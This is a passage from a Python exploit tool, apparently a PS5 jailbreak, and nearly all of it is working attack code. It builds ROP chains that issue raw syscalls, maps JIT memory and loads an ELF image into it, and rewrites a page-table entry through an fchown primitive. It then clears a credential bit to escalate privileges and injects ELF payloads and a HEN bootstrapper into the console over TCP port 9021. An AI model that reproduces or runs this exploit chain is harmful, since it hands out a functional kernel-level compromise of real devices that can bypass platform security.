                            a + F_OUT + 0x00, out=rep + ro + 0x10)
                    self.sc(r, 54, q['hitFd'] + 8, 0x4004A101,
                            a + F_OUT + 0x10, out=rep + ro + 0x18)
                    self.sc(r, 54, q['hitFd'] + 19, 0x4004A101,
                            a + F_OUT + 0x20, out=rep + ro + 0x20)
                rep, blobs = self.page_stage(q['pm4W24'], body, 0x20 + 5 * 8,
                                             extra_writes=[(a + F_OUT, 0x30)],
                                             post_reads=[0x30])
                if len(rep) != 0x20 + 40 or len(blobs[0]) != 0x30:
                    print('    jit_write missing'); return False
                w1 = s64(u64(rep, 0x20)); w2 = s64(u64(rep, 0x28))
                b = blobs[0]
                lb = u32(b, 0); hb = u32(b, 0x10); a82b = u32(b, 0x20)
                hiByte = (hb >> 24) & 0xFF
                bitsOk = (w1 == 0 and w2 == 0 and (hiByte & 0x60) == 0x60 and
                          (a82b & 0x80) != 0)
                q['jitW1'] = w1; q['jitW2'] = w2
                q['jitC1LoBack'] = lb; q['jitC1HiBack'] = hb
                q['jitA82Back'] = a82b; q['jitBitsOk'] = bitsOk
                print(f'    jit_write w1={w1} w2={w2} hi=0x{hb:08x} '
                      f'a82=0x{a82b:08x} bitsOk={bitsOk}')
                q['jxStep'] = 'create'; q['phase'] = 'jit_exec'
                continue
            # ── jit_exec ────────────────────────────────────────────
            if phase == 'jit_exec':
                step = q['jxStep']
                def to_verify():
                    q['jitDone'] = True; q['jxStep'] = 'done'; q['phase'] = 'verify'
                if step == 'create':
                    def builder(stage_addr, next_addr):
                        r = self.new_rop(stage_addr); rep = self.rep_addr(stage_addr)
                        self.sc(r, 533, 0, P756_JX_SIZE, 7, out=rep)
                        self.finish(r, stage_addr, next_addr, 8)
                        return wrap(r.build(), stage_addr)
                    rep = self.send_and_wait(self.cur_stage, builder, b'', 8, timeout=10)
                    if len(rep) != 8:
                        print('    jit create missing'); return False
                    fd = s64(struct.unpack('<Q', rep)[0])
                    q['jxExecFd'] = fd
                    print(f'    jit create execFd={fd}')
                    if fd >= 0: q['jxStep'] = 'alias'
                    else: to_verify()
                    continue
                if step == 'alias':
                    def builder(stage_addr, next_addr):
                        r = self.new_rop(stage_addr); rep = self.rep_addr(stage_addr)
                        self.sc(r, 534, q['jxExecFd'], 3, out=rep)
                        self.finish(r, stage_addr, next_addr, 8)
                        return wrap(r.build(), stage_addr)
                    rep = self.send_and_wait(self.cur_stage, builder, b'', 8, timeout=10)
                    if len(rep) != 8:
                        print('    jit alias missing'); return False
                    fd = s64(struct.unpack('<Q', rep)[0])
                    q['jxWriteFd'] = fd
                    print(f'    jit alias writeFd={fd}')
                    if fd >= 0: q['jxStep'] = 'map'
                    else: to_verify()
                    continue
                if step == 'map':
                    def builder(stage_addr, next_addr):
                        r = self.new_rop(stage_addr); rep = self.rep_addr(stage_addr)
                        self.sc(r, 480, q['xferFd'], P756_JX_SIZE, out=rep + 0x00)
                        self.sc(r, 477, 0, P756_JX_SIZE, 7, a4=1,
                                a5=q['jxExecFd'], out=rep + 0x08)
                        self.sc(r, 477, 0, P756_JX_SIZE, 3, a4=1,
                                a5=q['jxWriteFd'], out=rep + 0x10)
                        self.finish(r, stage_addr, next_addr, 0x18)
                        return wrap(r.build(), stage_addr)
                    rep = self.send_and_wait(self.cur_stage, builder, b'', 0x18, timeout=10)
                    if len(rep) != 0x18:
                        print('    jit map missing'); return False
                    trunc, rxa, rwa = struct.unpack('<3Q', rep)
                    q['jxTrunc'] = s64(trunc); q['jxRxAddr'] = rxa; q['jxRwAddr'] = rwa
                    rxok = 0x1000 < rxa < 0x20000000000000
                    rwok = 0x1000 < rwa < 0x20000000000000
                    print(f'    jit map trunc={s64(trunc)} rx=0x{rxa:x} rw=0x{rwa:x} '
                          f'ok={rxok and rwok}')
                    if s64(trunc) == 0 and rxok and rwok:
                        self.jit_img, self.jit_entry, elfok, self.symMap = \
                            self._build_elf_image(rxa)
                        if not elfok:
                            print('    ELF build failed'); to_verify(); continue
                        q['jxEntry'] = (rxa + self.jit_entry) & M64
                        q['jxOk'] = False
                        q['jxStep'] = 'image'
                    else:
                        to_verify()
                    continue
                if step == 'image':
                    rxa = q['jxRxAddr']; rwa = q['jxRwAddr']
                    def builder(stage_addr, next_addr):
                        r = self.new_rop(stage_addr); rep = self.rep_addr(stage_addr)
                        self.recv_into(r, rwa, P756_JX_SIZE, out=rep + 0x00)
                        self.finish(r, stage_addr, next_addr, 8,
                                    extra=[(rxa + 0x121D0, 0x10),
                                           (rxa + 0x12AA0, 0x10)])
                        return wrap(r.build(), stage_addr)
                    rep = self.send_and_wait(self.cur_stage, builder,
                                             self.jit_img, 8, timeout=25)
                    b0 = self.recv_n(0x10, 10); b1 = self.recv_n(0x10, 10)
                    if len(rep) != 8 or len(b0) != 0x10 or len(b1) != 0x10:
                        print(f'    jit image missing ({len(rep)}/{len(b0)}/{len(b1)})')
                        return False
                    v0 = u64(b0, 0); v1 = u64(b0, 8)
                    v2 = u64(b1, 0); v3 = u64(b1, 8)
                    exp0 = (rxa + 0x13732) & M64
                    exp1 = 0x8000005F
                    exp2 = self.symMap['malloc']; exp3 = self.symMap['memcpy']
                    img_ok = (s64(u64(rep, 0)) == P756_JX_SIZE and
                              v0 == exp0 and v1 == exp1 and v2 == exp2 and v3 == exp3)
                    q['jxImageOk'] = img_ok
                    print(f'    jit image readback v0=0x{v0:x} v1=0x{v1:x} '
                          f'v2=0x{v2:x} v3=0x{v3:x} ok={img_ok}')
                    if img_ok:
                        q['jxStep'] = 'stub'
                    else:
                        to_verify()
                    continue
                if step == 'stub':
                    rxa = q['jxRxAddr']; stub_addr = (rxa + 0x5F000) & M64
                    def builder(stage_addr, next_addr):
                        r = self.new_rop(stage_addr); rep = self.rep_addr(stage_addr)
                        r.qw(stub_addr)
                        self.store(r, rep)
                        self.finish(r, stage_addr, next_addr, 8)
                        return wrap(r.build(), stage_addr)
                    rep = self.send_and_wait(self.cur_stage, builder, b'', 8, timeout=10)
                    if len(rep) != 8:
                        print('    jit stub missing'); return False
                    eax = u64(rep, 0)
                    print(f'    jit stub eax=0x{eax:x} ok={eax == 0x41414141}')
                    if (eax & 0xFFFFFFFF) == 0x41414141:
                        q['jxStep'] = 'call'
                    else:
                        to_verify()
                    continue
                if step == 'call':
                    # R11cf: payload call INMEDIATO (sin wait ROP previo).  El
                    # thread ROP/pid 57 puede morir ~2.5-3 s; el socksrv :9021
                    # queda en el target y auto_send_hen reintenta el HEN
                    # hasta que el boot este listo (early-LNC retry).
                    # Build payload_args in sPage (0x300 zeroed)
                    sp = bytearray(0x300)
                    getpid_ptr = (self.LK + P756_SYMS_SYS['getpid']) & M64
                    sp_base = a + F_SPAGE
                    put_u64(sp, 0x00, getpid_ptr)
                    put_u64(sp, 0x08, sp_base + 0x100)
                    put_u64(sp, 0x10, sp_base + 0x120)
                    put_u64(sp, 0x18, q['kpPipeFile'] & M64)
                    put_u64(sp, 0x20, q['kpKdata'] & M64)
                    put_u64(sp, 0x28, sp_base + 0x140)
                    put_u32(sp, 0x100, q['kpPipe0'] & 0xFFFFFFFF)
                    put_u32(sp, 0x104, q['kpPipe1'] & 0xFFFFFFFF)
                    put_u32(sp, 0x120, q['kpMaster'] & 0xFFFFFFFF)
                    put_u32(sp, 0x124, q['kpVictim'] & 0xFFFFFFFF)
                    put_u32(sp, 0x140, 0)
                    entry_addr = q['jxEntry']
                    diag_addr = (q['jxRxAddr'] + 0x5D000) & M64
                    def builder(stage_addr, next_addr):
                        r = self.new_rop(stage_addr); rep = self.rep_addr(stage_addr)
                        self.recv_into(r, sp_base, 0x300, out=rep + 0x00)
                        # align even for ABI entry: pop_rdi gadget offset even
                        if (r.pos() // 8) % 2 == 1:
                            r.nop()
                        r.pop_rdi(sp_base)
                        r.qw(entry_addr)
                        self.store(r, rep + 0x08)
                        # read payloadout at sp_base+0x140 and R11be diag
                        self.finish(r, stage_addr, next_addr, 0x10,
                                    extra=[(sp_base + 0x140, 4),
                                           (diag_addr, 0x1F00)])
                        return wrap(r.build(), stage_addr)
                    rep = self.send_and_wait(self.cur_stage, builder, bytes(sp),
                                             0x10, timeout=30)
                    if len(rep) != 0x10:
                        print(f'    jit call report missing ({len(rep)}B)')
                        return False
                    blob = self.recv_n(4, 5)
                    diag = self.recv_n(0x1F00, 10)
                    if len(diag) == 0x1F00:
                        cnt = u32(diag, 0)
                        names = []
                        for i in range(min(cnt, 199)):
                            raw = diag[4 + i * 32:4 + (i + 1) * 32]
                            names.append(raw.split(b'\x00', 1)[0]
                                         .decode('latin1', 'replace'))
                        has = ('SceRedisServer' in names)
                        tsize = u32(diag, 0x1E00)
                        fstr = u32(diag, 0x1E04)
                        fpid = u32(diag, 0x1E08)
                        print(f'    payload diag: strcmp_calls={cnt} '
                              f'sysctl_size={tsize} first_struct={fstr} '
                              f'first_pid={fpid} names={names} '
                              f'has_SceRedisServer={has}')
                        q['payloadNames'] = names
                        q['payloadProcCount'] = (tsize // fstr) if fstr else fpid
                    else:
                        print(f'    payload diag missing ({len(diag)}B)')
                    eax = s64(u64(rep, 8))
                    outu = u32(blob, 0) if len(blob) == 4 else 0xFFFFFFFF
                    outs = outu if outu < 0x80000000 else outu - 0x100000000
                    ok = (outu == 0)
                    q['jxEax'] = eax; q['entryOut'] = outs; q['jxEntryOk'] = ok
                    q['jxOk'] = img_ok if False else (ok and q.get('jxImageOk', True))
                    print(f'    jit call entry=0x{entry_addr:x} eax=0x{eax & M64:x} '
                          f'payloadout=0x{outu:x} ({outs}) entryOk={ok}')
                    if self._jit_retry_after_fail(ok, outs):
                        continue
                    if ok:
                        # R11ck-17: clear socketex-blocking cred bit now,
                        # while the kprep fchown write primitive is still
                        # live (verify's _restore_all_targets removes it).
                        try:
                            self.unlock_socketex_cred()
                        except Exception as e:
                            print(f'    cred(socketex unlock) failed: {e}')
                    q['jitDone'] = True; q['jxStep'] = 'done'; q['phase'] = 'verify'
                    continue
                to_verify(); continue
            # ── verify ──────────────────────────────────────────────
            if phase == 'verify':
                def body(r, rep, ro):
                    for i in range(8):
                        self.sc(r, 54, q['hitFd'] + 28 + i, 0x4004A101,
                                a + F_DROUT + i * 4, out=rep + ro + i * 8)
                rep, blobs = self.page_stage(q['pm4W24'], body, 0x20 + 8 * 8,
                                             extra_writes=[(a + F_DROUT, 32)],
                                             post_reads=[32])
                if len(rep) != 0x20 + 64 or len(blobs[0]) != 32:
                    print('    verify missing'); return False
                blob = blobs[0]
                post = [u64(blob, 0), u64(blob, 8), u64(blob, 16), u64(blob, 24)]
                match = (post == q['flagsNew'])
                wrOk = all(x == 0 for x in q.get('writeRet', [1, 1, 1, 1]))
                q['verifyOk'] = match and wrOk
                print(f'    verify post={[hex(x) for x in post]} match={match} '
                      f'wrOk={wrOk} verifyOk={q["verifyOk"]}')
                if not self._restore_all_targets(q, 'verify'):
                    return False
                q['phase'] = 'cleanup'
                continue
            # ── remap_write fallback ────────────────────────────────
            if phase == 'remap_write':
                # Map sPage into P756_COPY, write modified page, remap DBG_S
                # PTE via fchown(slot40 -> pteSAddr), then thrash and verify.
                self.sPage = bytearray(self.sPage)
                def body(r, rep, ro):
                    self.sc(r, 478, q['xferFd'], 0, 0, out=rep + ro)
                    self.sc(r, 4, q['xferFd'], a + F_SPAGE, 0x1000, out=rep + ro + 8)
                    self.sc(r, 478, q['xferFd'], 0, 0, out=rep + ro + 0x10)
                    self.sc(r, 3, q['xferFd'], P756_COPY, 0x1000, out=rep + ro + 0x18)
                # need pre-load sPage into F_SPAGE via host payload too
                # reuse page_stage extra_payload and recv before body
                def body2(r, rep, ro):
                    self.recv_into(r, a + F_SPAGE, 0x1000, out=rep + ro)
                    body(r, rep, ro + 8)
                # First update slot40 = pteSAddr-0x14 in page24
                self.set_slot(40, (q['pteSAddr'] - 0x14) & M64)
                rep, blobs = self.page_stage(q['pm4W24'], body2, 0x20 + 0x28,
                                             extra_payload=bytes(self.sPage),
                                             post_reads=[])
                if len(rep) != 0x20 + 0x28:
                    print('    remap_write prep missing'); return False
                # fchown newPteS into pteSAddr via slot40
                nps = q['newPteS']
                def body3(r, rep, ro):
                    self.sc(r, 123, q['hitFd'] + 40, nps & 0xFFFFFFFF,
                            (nps >> 32) & 0xFFFFFFFF, out=rep + ro)
                    self.sc(r, 477, P756_BIG_VA, 0x2000000, 3, a4=0x1012,
                            a5=M64, out=rep + ro + 8)
                    self.sc(r, 3, q['zeroFd'], P756_BIG_VA, 0x2000000, out=rep + ro + 0x10)
                    for i in range(8):
                        self.sc(r, 54, q['hitFd'] + 28 + i, 0x4004A101,
                                a + F_DROUT + i * 4, out=rep + ro + 0x18 + i * 8)
                rep, blobs = self.page_stage(q['pm4W24'], body3, 0x20 + 0x18 + 64,
                                             extra_writes=[(a + F_DROUT, 32)],
                                             post_reads=[32])
                if len(rep) != 0x20 + 0x18 + 64 or len(blobs[0]) != 32:
                    print('    remap_write final missing'); return False
                blob = blobs[0]
                post = [u64(blob, 0), u64(blob, 8), u64(blob, 16), u64(blob, 24)]
                match = (post == q['flagsNew'])
                q['flagsPost'] = post
                print(f'    remap_write post={[hex(x) for x in post]} match={match}')
                if match:
                    q['writeRet'] = [0, 0, 0, 0]
                    eligible = (q.get('rootOk') and canon(q.get('curProc', 0)) and
                                q.get('hitFd', -1) >= 0 and q.get('twentyTwo') and
                                not q.get('jitDone'))
                    q['phase'] = 'jit_cred' if eligible else 'verify'
                else:
                    # thrash more then verify
                    q['phase'] = 'verify'
                continue
            # ── restore phase (failure) ─────────────────────────────
            if phase == 'restore':
                if not self._restore_all_targets(q, 'failure'):
                    return False
                q['phase'] = 'cleanup'
                continue
            # ── cleanup ─────────────────────────────────────────────
            if phase == 'cleanup':
                self._cleanup_fds(q)
                q['phase'] = 'done'
                break
            print(f'    unknown phase {phase}')
            return False
        print(f'    post phases end: phase={q["phase"]} verifyOk={q.get("verifyOk")} '
              f'jxOk={q.get("jxOk")} entryOut={q.get("entryOut")} '
              f'rootFinal={q.get("dbgRootFinal")}')
        return q['phase'] == 'done'

    def proc_list_once(self, timeout=15, chunk_timeout=10):
        """R11cb: sysctl(202, MIB {1,14,8,0}, oldp=arena+F_PROCLIST,
        oldlenp=&size (init PROCLIST_MAX), newp=NULL, r9=0) via ROP.
        Devuelve (ret, size, names_completos) o None.  Lee el buffer en
        chunks PROCLIST_CHUNK y parsea kinfo_proc (stride KINFO_PROC_SIZE,
        tdname en +0x1BF).  R11cj: chunk_timeout para heartbeats cortos."""
        a = self.arena
        buf_addr = a + F_PROCLIST
        cap = PROCLIST_MAX
        lens = []
        off = 0
        while off < cap:
            ln = min(PROCLIST_CHUNK, cap - off)
            lens.append(ln); off += ln
        def build(stage_addr, next_addr):
            r = self.new_rop(stage_addr)
            rep = self.rep_addr(stage_addr)
            r.pop_rax(cap)
            self.store(r, rep + 0x08)   # oldlenp inicial = capacidad
            self.clear_r9(r)
            r.align()
            r.set_r8(0)
            name_slot = r.pos() + 8
            r.pop_rdi(0)
            r.pop_rsi(4)
            r.pop_rdx(buf_addr)
            r.pop_rcx(rep + 0x08)
            r.qw(self.LK + SYSCALL_STUBS[202])
            self.store(r, rep + 0x00)
            xoff = 0
            extra = []
            for ln in lens:
                extra.append((buf_addr + xoff, ln)); xoff += ln
            self.finish(r, stage_addr, next_addr, 0x10, extra=extra)
            name_off = r.place(struct.pack('<4i', 1, 14, 8, 0))
            r.set(name_slot, r.addr(name_off))
            return wrap(r.build(), stage_addr)
        rep = self.send_and_wait(self.cur_stage, build, b'', 0x10,
                                 timeout=timeout)
        if len(rep) != 0x10:
            print(f'    boot wait: proc list report missing ({len(rep)}B)')
            return None
        parts = []
        for ln in lens:
            b = self.recv_n(ln, chunk_timeout)
            if len(b) != ln:
                print(f'    boot wait: proc buffer missing ({len(b)}/{ln}B)')
                return None
            parts.append(b)
        buf = b''.join(parts)
        ret = s64(u64(rep, 0)); size = u64(rep, 8)
        names = []
        if ret == 0 and size >= KINFO_PROC_SIZE:
            n = min(size // KINFO_PROC_SIZE, cap // KINFO_PROC_SIZE)
            for i in range(n):
                o = i * KINFO_PROC_SIZE + 0x1BF
                names.append(buf[o:o + 32].split(b'\x00', 1)[0]
                             .decode('latin1', 'replace'))
        return ret, size, names

    def postcall_boot_gate(self):
        """R11cj: red de seguridad post-payload-call (HIT TARDIO).
        Decide si enviar HEN segun la lista COMPLETA de procesos:
          - full>=4 (FULL_BOOT_MARKERS subset) -> True (enviar HEN).
            Positivo valido desde bootProbeNames (completo) o payloadNames
            truncado (ver los 4 marcadores ya prueba que estan).
          - full<4 -> log + heartbeats proc_list_once cada
            MOTO_POSTCALL_STEP (def 0.25s) hasta full>=4 o
            MOTO_POSTCALL_WAIT (def 4s); probe con timeout corto
            MOTO_POSTCALL_PROBE_TIMEOUT (def 1s).
            Si full>=4: guarda bootProbeNames/Procs frescos -> True.
            Si probe FALLIDO (canal muerto) o timeout: log C' y False
            (NO enviar bootstrapper; no tocar boot_state).
        Negativo con payloadNames truncado: el primer heartbeat usa
        proc_list_once (lista completa) para decidir, no el diag truncado.
        """
        import os
        q = self.q

        def _markers(names):
            return sorted(set(names or []) & FULL_BOOT_MARKERS)

        # Positivo directo (sin heartbeats): 4 marcadores ya visibles.
        for key, pkey in (('bootProbeNames', 'bootProbeProcs'),
                          ('payloadNames', 'payloadProcCount')):
            nm = q.get(key)
            if nm and FULL_BOOT_MARKERS.issubset(set(nm)):
                print(f'    post-call: full={_markers(nm)} '
                      f'procs={q.get(pkey)} -> enviar HEN directo')
                return True
        # full<4 (o truncado): heartbeats con lista completa.
        if q.get('bootProbeNames'):
            names0 = q.get('bootProbeNames') or []
            procs0 = q.get('bootProbeProcs')
        else:
            names0 = q.get('payloadNames') or []
            procs0 = q.get('payloadProcCount')
        full0 = _markers(names0)
        try:
            step_s = float(os.environ.get('MOTO_POSTCALL_STEP', '0.25'))
        except Exception:
            step_s = 0.25
        if step_s <= 0:
            step_s = 0.1
        try:
            wait_s = float(os.environ.get('MOTO_POSTCALL_WAIT', '4'))
        except Exception:
            wait_s = 4.0
        if wait_s < 0:
            wait_s = 0.0
        try:
            probe_to = float(os.environ.get(
                'MOTO_POSTCALL_PROBE_TIMEOUT', '1.0'))
        except Exception:
            probe_to = 1.0
        if probe_to <= 0:
            probe_to = 1.0
        print(f'    post-call: full<4 (full={full0} procs={procs0}) -> '
              f'heartbeats {step_s:.2f}s (max {wait_s:.1f}s)')
        t0 = time.time()
        probe = 0
        last_procs = procs0
        last_full = full0
        while True:
            elapsed = time.time() - t0
            if elapsed + 1e-9 >= wait_s:
                break
            slp = min(step_s, max(0.0, wait_s - elapsed))
            if slp > 0:
                time.sleep(slp)
            probe += 1
            res = self.proc_list_once(timeout=probe_to,
                                      chunk_timeout=probe_to)
            elapsed = time.time() - t0
            if res is None:
                print(f'    post-call: probe FALLIDO en probe={probe} '
                      f'(t={elapsed:.2f}s) canal muerto')
                print(f"    post-call: NO ENVIO HEN (clase C': canal muerto "
                      f't={elapsed:.2f}s procs={last_procs} '
                      f'full={last_full}) -> sin boot_state')
                return False
            ret, size, pnames = res
            last_procs = ((size // KINFO_PROC_SIZE)
                          if (ret == 0 and size >= KINFO_PROC_SIZE) else None)
            nset = set(pnames)
            last_full = sorted(nset & FULL_BOOT_MARKERS)
            settled = FULL_BOOT_MARKERS.issubset(nset)
            q['bootProbeNames'] = pnames
            q['bootProbeProcs'] = last_procs
            q['bootProbeSettled'] = settled
            q['bootWaitProcs'] = last_procs
            print(f'    post-call: heartbeat probe={probe} '
                  f't={elapsed:.2f}s procs={last_procs} full={last_full}')
            if settled:
                print(f'    post-call: settled en t={elapsed:.2f}s '
                      f'(procs={last_procs} full={last_full}) -> enviar HEN')
                return True
        elapsed = time.time() - t0
        print(f"    post-call: NO ENVIO HEN (clase C': timeout "
              f't={elapsed:.2f}s procs={last_procs} full={last_full}) '
              '-> sin boot_state')
        return False

    def wait_boot_settled_before_call(self):
        """R11cb/cc/ce: espera host-side hasta que la lista COMPLETA de kinfo
        contenga FULL_BOOT_MARKERS (4 daemons; sin SceVideoCore2K).
        R11cf: YA NO se invoca en step 'call' (un probe sin respuesta pierde
        la carrera con la vida de pid 57); se conserva para diagnostico/smoke.
        Gate:
        el conteo solo no vale (moto-95: 76 transitorio -> 72 real).  R11cc:
        sin sleeps largos: MOTO_BOOT_STEP 0.25s y un stage ROP de probe en
        cada paso (moto-96/93b murieron tras sleep host de 5s).  Guarda
        q['bootProbeNames'], q['bootProbeProcs'], q['bootProbeSettled'].
        MOTO_BOOT_WAIT 90s (0=off)."""
        import os
        try:
            wait_s = float(os.environ.get('MOTO_BOOT_WAIT', '90'))
        except Exception:
            wait_s = 90.0
        try:
            step_s = float(os.environ.get('MOTO_BOOT_STEP', '0.25'))
        except Exception:
            step_s = 0.25
        if wait_s <= 0:
            print('    boot wait: skipped (MOTO_BOOT_WAIT<=0)')
            return None
        if step_s <= 0:
            step_s = 0.1
        t0 = time.time()
        attempt = 0
        procs = None
        full = []
        while True:
            attempt += 1
            res = self.proc_list_once()
            if res is None:
                print(f'    boot wait: probe FALLIDO en probe={attempt} '
                      f'(t={time.time() - t0:.2f}s) tras procs={procs} full={full}; '
                      'canal muerto -> payload call sin espera')
                return None
            ret, size, names = res
            procs = (size // KINFO_PROC_SIZE) if (ret == 0 and size >= KINFO_PROC_SIZE) else None
            nset = set(names)
            full = sorted(nset & FULL_BOOT_MARKERS)
            settled = FULL_BOOT_MARKERS.issubset(nset)
            elapsed = time.time() - t0
            self.q['bootProbeNames'] = names
            self.q['bootProbeProcs'] = procs
            self.q['bootProbeSettled'] = settled
            if settled:
                print(f'    boot wait: probe={attempt} procs={procs} '
                      f'(size={size}) full={full} settled -> payload call ahora '
                      f'(t={elapsed:.2f}/{wait_s:.1f}s)')
                self.q['bootWaitProcs'] = procs
                self.q['bootSettledAtCall'] = True
                return procs
            if elapsed >= wait_s or attempt > 4000:
                print(f'    boot wait: TIMEOUT probe={attempt} ret={ret} '
                      f'size={size} procs={procs} full={full} '
                      f'(t={elapsed:.2f}/{wait_s:.1f}s) -> payload call igual')
                self.q['bootWaitProcs'] = procs
                self.q['bootSettledAtCall'] = False
                return procs
            slp = min(step_s, max(0.0, wait_s - elapsed))
            print(f'    boot wait: probe={attempt} ret={ret} size={size} '
                  f'procs={procs} full={full} (t={elapsed:.2f}/{wait_s:.1f}s) -> '
                  f'sleep {slp:.2f}s')
            time.sleep(slp)


def probe_post_death(ps5_ip, log=print):
    """R11bx sonda PC-only: tras fallo de post phases, comprobar listeners
    TCP para localizar hasta donde llego el payload:
      9021 socksrv del elfldr inyectado en el target
      5055 health HEN, 9048 HEN
    Solo connect/close (timeout 0.4s); no envia nada ni modifica estado."""
    import socket
    if not ps5_ip:
        return {}
    st = {}
    for port in (9021, 5055, 9048):
        so = socket.socket(); so.settimeout(0.4)
        try:
            so.connect((ps5_ip, port)); st[port] = True
        except Exception:
            st[port] = False
        finally:
            so.close()
    log(f'[SONDA] post-fallo TCP: 9021={"open" if st[9021] else "closed"} '
        f'5055={"open" if st[5055] else "closed"} '
        f'9048={"open" if st[9048] else "closed"}')
    if st[9021]:
        log('[SONDA] 9021 open -> elfldr inyectado en target sigue vivo; '
            'payload murio despues (detach/return)')
    else:
        log('[SONDA] 9021 closed -> payload murio antes de levantar socksrv '
            '(pt_attach/inject)')
    return st


def boot_phase_info(proc_names, proc_count):
    """R11by: fase de arranque segun payload diag (proc_names/proc_count).
    Evidencia moto-47..100: EALREADY en boot intermedio; estado con 4
    daemons (fs_cleaner/SceDiscordDaemon/SceVrTrackerDaemon/
    SceSystemLogger2) dio HEN_LIVE (moto-57, 75 procs sin SceVideoCore2K).
    SceVideoCore2K (76o proc) llega ~6 s despues y no es necesario."""
    names = set(proc_names or [])
    full = sorted(names & FULL_BOOT_MARKERS)
    try:
        pc = int(proc_count) if proc_count is not None else None
    except Exception:
        pc = None
    # R11cb: settled = 5 marcadores en la lista COMPLETA o count>=76 (solo
    # heuristica para llamadas con payloadNames truncado / sin probe).
    settled = (FULL_BOOT_MARKERS <= names) or (
        pc is not None and pc >= FULL_BOOT_PROCS)
    return {'settled': settled, 'procs': pc, 'full_markers': full}


def send_post_jailbreak_elf(ps5_ip, path, wait=30.0, log=print):
    """Jailbreak-only: send a local ELF to the elfldr socksrv (TCP 9021).

    Used when MOTO_POST_ELF is set: after verifyOk the fork skips the
    AniketosHEN bootstrapper and sends this ELF (e.g. pldmgr) instead.
    elfldr reads the ELF and streams its stdout back on the socket.
    """
    import socket
    try:
        with open(path, 'rb') as fp:
            data = fp.read()
    except OSError as e:
        log(f'[INJECT] cannot read {path}: {e}')
        return False
    if len(data) < 64 or data[:4] != b'\x7fELF':
        log(f'[INJECT] not an ELF file: {path}')
        return False
    log(f'[INJECT] sending {os.path.basename(path)} ({len(data)}B) -> {ps5_ip}:9021')
    # The elfldr socksrv :9021 opens a little after verifyOk (the fork's
    # auto_send_hen waits up to 25s for it).  Poll until it accepts.
    try:
        sock_wait = float(os.environ.get('MOTO_POST_ELF_WAIT_PORT', '25'))
    except Exception:
        sock_wait = 25.0
    deadline = time.time() + sock_wait
    s = None
    while time.time() < deadline:
        try:
            s = socket.create_connection((ps5_ip, 9021), timeout=1)
            break
        except OSError:
            s = None
            time.sleep(0.5)
    if s is None:
        log(f'[INJECT] 9021 did not open for {ps5_ip} within {sock_wait:.0f}s')
        return False
    log('[INJECT] 9021 open')
    try:
        s.settimeout(0.5)
        s.sendall(data)
        log(f'[INJECT] sent; waiting up to {wait:.0f}s for payload output')
        deadline = time.time() + wait
        buf = b''
        lines = 0
        while time.time() < deadline:
            try:
                ch = s.recv(4096)
                if not ch:
                    break
                buf += ch
                while b'\n' in buf:
                    line, buf = buf.split(b'\n', 1)
                    txt = line.decode('utf-8', 'replace').strip()
                    if txt:
                        log('[INJECT] ' + txt)
                        lines += 1
            except socket.timeout:
                continue
        if buf.strip():
            log('[INJECT] ' + buf.decode('utf-8', 'replace').strip())
        log(f'[INJECT] done: payload output lines={lines}')
        return True
    except OSError as e:
        log(f'[INJECT] send failed: {e}')
        return False
    finally:
        try:
            s.close()
        except OSError:
            pass


def send_payloads(ps5_ip, elf_paths, wait=30.0, log=print, port=9021):
    """Send one or more ELF files to the elfldr socksrv (TCP 9021) over IPv6
    link-local after a successful jailbreak (verifyOk && jxOk).  Mirrors
    Gl0ttis --send: waits up to `wait` s for the port, then sends each ELF in
    order.  Used when MOTO_SEND is set (comma-separated paths from exploit.py
    --send).  elfldr streams the payload's stdout back on the socket; we print
    it as [INJECT] lines.
    """
    import socket
    if not elf_paths:
        return True
    if isinstance(elf_paths, str):
        elf_paths = [elf_paths]
    # Resolve link-local: reuse the ps5_ip (IPv4) or fall back to the caller
    # providing a host; Gl0ttis uses the Solicit source link-local.  Here we
    # accept the IPv4 used by MOTO_POST_ELF so the socksrv is reachable on the
    # same LAN.
    s = None
    deadline = time.time() + wait
    while time.time() < deadline:
        try:
            s = socket.create_connection((ps5_ip, port), timeout=1)
            break
        except OSError:
            s = None
            time.sleep(0.5)
    if s is None:
        log(f'[INJECT] 9021 did not open for {ps5_ip} within {wait:.0f}s')
        return False
    s.close()
    time.sleep(1)
    ok = True
    for path in elf_paths:
        path = path.strip()
        if not path:
            continue
        try:
            with open(path, 'rb') as fp:
                data = fp.read()
        except OSError as e:
            log(f'[INJECT] cannot read {path}: {e}')
            ok = False
            continue
        if len(data) < 64 or data[:4] != b'\x7fELF':
            log(f'[INJECT] not an ELF file: {path}')
            ok = False
            continue
        name = os.path.basename(path)
        log(f'[INJECT] sending {name} ({len(data)}B) -> {ps5_ip}:{port}')
        try:
            s = socket.create_connection((ps5_ip, port), timeout=10)
            s.sendall(data)
            s.shutdown(socket.SHUT_WR)
            try:
                resp = s.recv(256)
            except OSError:
                resp = b''
            s.close()
            status = resp.decode('utf-8', errors='replace').split('\n')[0].strip() if resp else 'ok'
            log(f'[INJECT] sent {name}: {status}')
        except OSError as e:
            log(f'[INJECT] failed to send {name}: {e}')
            ok = False
        time.sleep(1)
    return ok


def _payload_wait_seconds():
    """Post-exploit wait (openwrt-ps5blu payload_start_delay/payload_min_total).

    payload_start_delay = extra wait after verifyOk before sending the ELF.
    payload_min_total   = minimum time from the first Solicit to the ELF send
                          (EXPLOIT_T0 is set by exploit.py before
                          run_growth_full).  Defaults are 0 (disabled) so the
                          existing behaviour is unchanged unless set.
    """
    try:
        start = float(os.environ.get('MOTO_PAYLOAD_START_DELAY', '0') or 0)
    except Exception:
        start = 0.0
    try:
        mint = float(os.environ.get('MOTO_PAYLOAD_MIN_TOTAL', '0') or 0)
    except Exception:
        mint = 0.0
    if mint <= 0:
        return max(0.0, start)
    t0 = globals().get('EXPLOIT_T0')
    elapsed = max(0.0, time.time() - t0) if t0 else 0.0
    return max(start, mint - elapsed)


def auto_send_hen(ps5_ip, artifacts_dir='/artifacts', log=print,
                  proc_names=None, proc_count=None):
    """Send kstuff + AniketosHEN 2.1 bootstrapper to socksrv :9021.

    Mirrors kraken-http-host/host.py auto-HEN flow without needing host.py
    inside the forge-toolbox container.  The P3 kstuff ELF is attempted
    before HEN (known-good order), and retried after HEN reports shellui:true
    if the pre-HEN load failed or its success marker was not observed.
    Returns True if HEN health reports shellui:true.
    """
    import socket, time, os, json, urllib.request
    # R11ap/user plan: HEN only, no kstuff (default skip; MOTO_NO_KSTUFF=0
    # restores the old pre-HEN + post-HEN kstuff attempts).
    no_kstuff = (os.environ.get('MOTO_NO_KSTUFF', '1').strip().lower()
                 not in ('0', 'false', 'no', 'off'))
    if not ps5_ip:
        log('[AUTO-HEN] no PS5 IP; skipping')
        return False
    kstuff = os.path.join(artifacts_dir, 'kstuff',
